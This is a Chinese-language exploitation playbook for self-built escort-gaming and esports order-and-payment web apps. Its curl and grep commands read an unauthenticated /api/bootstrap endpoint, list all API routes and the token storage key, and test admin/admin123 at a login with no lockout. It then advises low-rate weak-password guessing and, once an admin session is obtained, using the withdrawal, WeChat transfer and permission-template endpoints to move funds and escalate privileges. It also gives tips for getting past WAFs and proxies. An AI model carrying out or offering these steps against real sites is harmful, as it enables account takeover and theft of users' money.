# 自研「陪玩/电竞订单资金系统」/api/bootstrap 未鉴权泄露 + 前端路由全量暴露

适用目标画像：自研 SPA（Vue/原生 JS）+ 同源 `/api/*` JSON 接口（响应统一包一层 `{"ok":true,"data":{...}}` 或 `{"ok":false,"error":"..."}`），
陪玩/护航/代练/电竞下单类业务，token 存 localStorage（本项目 key = `naiyue_auth_token`，换站 grep 找同款命名）。

## 前置条件
- HTTPS 可达目标（IP 直连或域名），带浏览器 UA；代理环境加 `--noproxy '*'`（或走 `-x`），避免 fake-ip 干扰。
- 无需任何账号 / Cookie / Token。

## 步骤 1：一级判据 —— 匿名读全量业务配置
```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36' \
 https://TARGET/api/bootstrap -o bootstrap.json -w '%{http_code} %{size_download}\n'
```
判据：`200` + 十几 KB JSON，`{"ok":true,"data":{...}}`，字段通常含：
- `business_types`（业务类型，如陪玩/护航）
- `bomb_rules_global` / 规则数组（地图加价规则等）
- `settle_mode_labels`（结算模式文案）
- `categories[]`（档位：`code`、`tier_name`、`base_price` —— 完整价目体系）

## 步骤 2：负控（证明是漏挂而非全站裸奔）
```bash
curl -sk --noproxy '*' https://TARGET/api/analytics -w '\n%{http_code}\n' # 期望 401 {"ok":false,"error":"请先登录账号"}
curl -sk --noproxy '*' https://TARGET/api/bosses -w '\n%{http_code}\n' # 可能 200 但 count=0（空业务）
```
只有 `analytics` 这类敏感接口 401、而 `bootstrap` 200，才说明鉴权框架存在、bootstrap 属个别漏挂。

## 步骤 3：从前端内联 JS 扒 API 地图
```bash
curl -sk --noproxy '*' https://TARGET/ -o index.html
grep -oE '"/api/[A-Za-z0-9_/{}.-]+"' index.html | tr -d '"' | sort -u
# 或提取 localStorage token key：
grep -oE "localStorage\.(getItem|setItem)\(['\"][^'\"]+" index.html
```
命中判据：一次拿到数十个（本例 81 个）`/api/*` 路由。重点挑资金/后台类：
```
/api/withdrawals 提现
/api/wxpay/transfer 微信代付/转账（资金下发关键）
/api/coupons/admin 优惠券后台
/api/perm-templates/save 权限模板保存（提权入口）
/api/users/{id} 用户对象
/api/auth/login /api/auth/register
```

## 步骤 4：登录口特征（决定后续弱凭据策略）
```bash
curl -sk --noproxy '*' -X POST https://TARGET/api/auth/login \
 -H 'Content-Type: application/json' -d '{"username":"admin","password":"admin123"}' -w '\n%{http_code}\n'
```
本例返回 `401 {"ok":false,"error":"账号或密码不正确，请重试"}`，**无验证码、无锁定** → 可低速定向弱凭据验证（注意只做少量、带对照组，命中后立刻转后台资产操作）。

## 后续利用方向（拿到 admin/站长会话后）
- `/api/withdrawals` 审提现单，`/api/wxpay/transfer` 走代付下发；
- `/api/perm-templates/save` 或 `/api/users/{id}` 改角色/权限；
- 结合 `categories.base_price` 核对资金口径。

## 失败/常见原因
- 返回 SPA 外壳（HTML）而非 JSON → 路径或前缀不对，或走了代理 fake-ip；改 `--noproxy '*'` / `--resolve` 钉源站 IP。
- `bootstrap` 也 401 → 该站鉴权口径不同，改从前端 JS 找其它只读接口。
- UA 置空被前置 WAF 403 → 固定浏览器 UA。
- login 返回 429/验证码 → 该站有风控，降速并停止批量。
